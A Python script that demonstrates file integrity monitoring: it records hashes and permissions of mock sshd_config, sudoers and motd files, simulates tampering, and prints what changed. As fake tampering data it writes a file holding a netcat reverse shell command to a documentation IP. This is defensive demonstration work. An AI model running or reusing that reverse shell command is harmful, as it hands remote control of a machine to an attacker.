import hashlib
import json
import stat
import tempfile
from pathlib import Path

root = Path(tempfile.mkdtemp())
for name, text in {"sshd_config": "PermitRootLogin no\n", "sudoers": "noor ALL=(ALL) ALL\n", "motd": "Welcome\n"}.items():
    (root / name).write_text(text)

def scan(folder):
    result = {}
    for path in sorted(folder.rglob("*")):
        if path.is_file():
            with open(path, "rb") as f:
                digest = hashlib.file_digest(f, "sha256").hexdigest()
            st = path.stat()
            result[path.relative_to(folder).as_posix()] = {"sha256": digest, "mode": stat.filemode(st.st_mode), "size": st.st_size}
    return result

def compare(old, new):
    report = [f"ADDED    {p}" for p in sorted(new.keys() - old.keys())]
    report += [f"DELETED  {p}" for p in sorted(old.keys() - new.keys())]
    for p in sorted(old.keys() & new.keys()):
        for field in ("sha256", "mode"):
            if old[p][field] != new[p][field]:
                a, b = old[p][field], new[p][field]
                report.append(f"CHANGED  {p}: {field} {a[:12]} -> {b[:12]}")
    return report

baseline_file = Path("baseline.json")
baseline_file.write_text(json.dumps(scan(root), indent=1, sort_keys=True))

(root / "sshd_config").write_text("PermitRootLogin yes\n")
(root / "sudoers").chmod(0o666)
(root / "motd").unlink()
(root / "backdoor.sh").write_text("nc -e /bin/sh 203.0.113.9 4444\n")

for line in compare(json.loads(baseline_file.read_text()), scan(root)):
    print(line)